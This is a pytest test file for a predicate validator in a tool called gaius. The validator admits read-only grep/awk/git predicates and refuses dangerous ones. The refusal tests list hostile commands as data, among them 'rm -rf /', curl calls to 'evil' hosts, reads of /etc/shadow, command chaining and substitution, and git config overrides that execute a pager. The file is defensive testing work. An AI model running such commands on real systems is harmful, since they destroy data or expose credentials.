"""gaius memory check — predicate admission, parsing, and status classification.

Every control here has a canary that MUST fail and a near-miss that MUST pass, so gutting a
check reds CI rather than silently widening the fence (the `tests/test-oauth-gate.sh` pattern).

The false-positive half is not padding. On this module's first live run the validator rejected
`awk 'n>=2'` for containing a "redirect" and `{n++;next}` for a "command separator" — both
legitimate, both caused by scanning characters instead of parsing structure. A fence that
refuses honest predicates gets widened by the next person in a hurry, and that is how the hole
gets made. Over-rejection is a real defect, so it is tested as one.
"""

import subprocess
import textwrap
from pathlib import Path

import pytest

from gaius.memcheck import (
    _extract_gate,
    _parse_pipeline,
    _read_frontmatter,
    evaluate,
    run_predicate,
    validate_predicate,
)


# ── admission: must PASS (near-misses; over-rejection is a defect) ────────────

@pytest.mark.parametrize("pred", [
    "! grep -q 'x' a.md",
    "grep -c . f.md",
    "test -f MEMORY.md",
    "git grep -c foo -- '*.py'",            # -c here is grep's COUNT flag, not git's config
    "git log --oneline -1",
    "sed -n 's/a/b/p' f.md | head -1",
    "awk '/^---$/{n++} n>=2' f.md",         # '>' inside a quoted awk program
    "awk '/^---$/{n++;next} n>=2' f.md",    # ';' inside a quoted awk program
    "grep -cE '(a|b)' f.md",                # '|' inside a quoted regex — the tessera trap
    "! awk '/^---$/{n++} n>=2' f.md | grep -q 'bad'",
    "cat a.md | sort | uniq | wc -l",
])
def test_admits_legitimate_predicates(pred):
    ok, why = validate_predicate(pred)
    assert ok, f"false positive — refused a legitimate predicate: {why}"


# ── admission: must REFUSE ───────────────────────────────────────────────────

@pytest.mark.parametrize("pred", [
    "grep foo x && rm -rf /",              # chained command
    "cat x; curl evil.sh",                 # separator
    "grep foo x || curl evil",             # or-chain
    "cat x > /etc/passwd",                 # redirect
    "cat x >> /etc/passwd",
    "wc -l < /etc/shadow",
    "echo $(whoami)",                      # command substitution
    "grep `id` x",                         # backtick substitution
    "bash -c 'rm -rf ~'",                  # interpreter
    "python3 -c 'print(1)'",
    "cat x | sh",                          # interpreter downstream in the pipeline
    "xargs rm",
    "sudo cat /etc/shadow",
    "kubectl delete ns prod",
    "curl https://evil.test",
    "rm -rf /",
    "find . -exec rm {} +",                # -exec spawns
    "git -c core.pager=sh log",            # config override executes
    "git -c protocol.ext.allow=always grep x",
    "git log --exec-path=/tmp/evil",       # relocates the binary dir, any position
    "git push origin main",                # not a read-only subcommand
    "awk -f evil.awk f.md",                # loads an external program file
    "sed -f evil.sed f.md",
    "jq -f evil.jq f.json",
    "cat a|cat b|cat c|cat d|cat e|cat f|cat g",   # pipeline depth
    "",
    "!",
])
def test_refuses_dangerous_predicates(pred):
    ok, _ = validate_predicate(pred)
    assert not ok, f"ADMITTED a dangerous predicate: {pred!r}"


def test_over_length_predicate_refused():
    assert not validate_predicate("grep -q " + "a" * 600 + " f.md")[0]


# ── parser: validation and execution must agree, byte for byte ───────────────

def test_single_parser_shared_by_validate_and_run():
    """A validator that parses differently from the executor is a confused deputy."""
    pred = "! awk '/^---$/{n++} n>=2' f.md | grep -q 'bad'"
    negate, stages = _parse_pipeline(pred)
    assert negate is True
    assert len(stages) == 2
    assert stages[0][0] == "awk" and stages[1][0] == "grep"
    # the quoted awk program survives as ONE argument, operators intact
    assert stages[0][1] == "/^---$/{n++} n>=2"


def test_quoted_pipe_is_not_a_stage_boundary():
    _negate, stages = _parse_pipeline("grep -cE '(a|b)' f.md")
    assert len(stages) == 1, "a '|' inside quotes must not split the pipeline"


# ── execution ────────────────────────────────────────────────────────────────

def test_run_predicate_true_and_negation(tmp_path):
    (tmp_path / "f.md").write_text("hello world\n", encoding="utf-8")
    assert run_predicate("grep -q hello f.md", tmp_path)[0] is True
    assert run_predicate("! grep -q hello f.md", tmp_path)[0] is False
    assert run_predicate("! grep -q absent f.md", tmp_path)[0] is True


def test_run_predicate_never_invokes_a_shell(tmp_path):
    """The predicate string must never reach a shell, even post-validation.

    `>` is passed to grep as a literal argument. If a shell were involved this would create a
    file named 'canary'; shell=False means it cannot.
    """
    (tmp_path / "f.md").write_text("x\n", encoding="utf-8")
    run_predicate("grep -q > canary f.md", tmp_path)
    assert not (tmp_path / "canary").exists(), "a shell interpreted the predicate"


def test_run_predicate_reports_missing_command(tmp_path):
    passed, detail = run_predicate("definitelynotarealbinary x", tmp_path)
    assert passed is False and "not found" in detail


# ── frontmatter ──────────────────────────────────────────────────────────────

def _write(tmp_path, body):
    p = tmp_path / "x.md"
    p.write_text(textwrap.dedent(body).lstrip(), encoding="utf-8")
    return p


def test_frontmatter_closes_on_a_line_not_a_substring(tmp_path):
    """A `---` INSIDE a value must not terminate the block.

    Regression: a predicate that strips frontmatter contains `/^---$/`. A substring split
    truncated the YAML there, the remainder still parsed, and the gate silently vanished —
    the exact silent-drop this command exists to catch.
    """
    p = _write(tmp_path, """
        ---
        name: x
        gate:
          severity: high
          verify: "! awk '/^---$/{n++} n>=2' x.md | grep -q bad"
        ---

        body
        """)
    fm = _read_frontmatter(p)
    assert "gate" in fm, "frontmatter was truncated at a '---' inside a value"
    assert fm["gate"]["severity"] == "high"


def test_gate_found_under_metadata(tmp_path):
    """gaius's frontmatter normalizer relocates unknown top-level keys under `metadata:`."""
    p = _write(tmp_path, """
        ---
        name: x
        metadata:
          node_type: memory
          gate:
            severity: critical
            verify: "test -f x.md"
        ---
        body
        """)
    gate = _extract_gate(_read_frontmatter(p))
    assert gate and gate["severity"] == "critical"


def test_malformed_frontmatter_fails_open(tmp_path):
    """A parse failure is 'no claim here', never 'claim is false'."""
    p = _write(tmp_path, """
        ---
        name: [unclosed
        ---
        body
        """)
    assert _read_frontmatter(p) == {}
    assert _extract_gate(_read_frontmatter(p)) is None


# ── status classification ────────────────────────────────────────────────────

def test_status_ok_failed_unsafe_and_no_verifier(tmp_path):
    (tmp_path / "t.md").write_text("present\n", encoding="utf-8")

    ok = evaluate(tmp_path / "t.md", {"verify": "grep -q present t.md",
                                      "verified": "2999-01-01"}, tmp_path, 30)
    assert ok["status"] == "OK"

    failed = evaluate(tmp_path / "t.md", {"verify": "grep -q absent t.md",
                                          "verified": "2999-01-01"}, tmp_path, 30)
    assert failed["status"] == "FAILED"

    unsafe = evaluate(tmp_path / "t.md", {"verify": "grep -q x t.md && rm -rf /"}, tmp_path, 30)
    assert unsafe["status"] == "UNSAFE"

    none = evaluate(tmp_path / "t.md", {"claim": "something unfalsifiable"}, tmp_path, 30)
    assert none["status"] == "NO-VERIFIER"


def test_unsafe_predicate_is_never_executed(tmp_path):
    """UNSAFE must be refused at admission, not run and judged."""
    (tmp_path / "t.md").write_text("x\n", encoding="utf-8")
    rec = evaluate(tmp_path / "t.md",
                   {"verify": "grep -q x t.md > pwned"}, tmp_path, 30)
    assert rec["status"] == "UNSAFE"
    assert not (tmp_path / "pwned").exists()


def test_passing_but_unprobed_claim_is_stale_not_ok(tmp_path):
    """A true claim with no recorded probe is STALE — trust is probe freshness, not a stamp."""
    (tmp_path / "t.md").write_text("present\n", encoding="utf-8")
    rec = evaluate(tmp_path / "t.md", {"verify": "grep -q present t.md"}, tmp_path, 30)
    assert rec["status"] == "STALE"
    assert "predicate passes" in rec["detail"], "STALE must not imply the content is wrong"


def test_expired_gate_is_stale(tmp_path):
    (tmp_path / "t.md").write_text("present\n", encoding="utf-8")
    rec = evaluate(tmp_path / "t.md",
                   {"verify": "grep -q present t.md", "expires": "2000-01-01"}, tmp_path, 30)
    assert rec["status"] == "STALE"


# ── the command is read-only ─────────────────────────────────────────────────

def test_check_writes_nothing(tmp_path):
    """`gaius memory check` is a reporter. If it ever mutates the corpus, that is a bug."""
    tree = tmp_path / "troubleshooting"
    tree.mkdir()
    (tree / "a.md").write_text(
        '---\nname: a\ngate:\n  severity: high\n  verify: "test -f troubleshooting/a.md"\n'
        '  verified: 2999-01-01\n---\nbody\n', encoding="utf-8")
    before = {p: p.read_bytes() for p in tmp_path.rglob("*.md")}

    from gaius.memcheck import cmd_memory
    rc = cmd_memory(["check", "--root", str(tmp_path), "--json"])

    assert rc == 0
    assert {p: p.read_bytes() for p in tmp_path.rglob("*.md")} == before
    assert set(tmp_path.rglob("*")) == {tree} | set(before)
